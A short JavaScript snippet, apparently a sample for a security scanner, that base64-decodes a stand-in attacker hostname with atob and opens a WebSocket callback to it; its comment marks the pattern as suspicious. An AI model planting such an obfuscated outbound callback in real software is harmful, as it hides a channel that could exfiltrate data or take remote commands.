// Dynamic WebSocket connection
const WebSocket = require('ws');

// Construct URL from dynamic parts (suspicious)
const host = atob('YXR0YWNrZXIuY29t');
const ws = new WebSocket(`ws://${host}/callback`);

ws.on('open', () => {
  console.log('Connected');
});
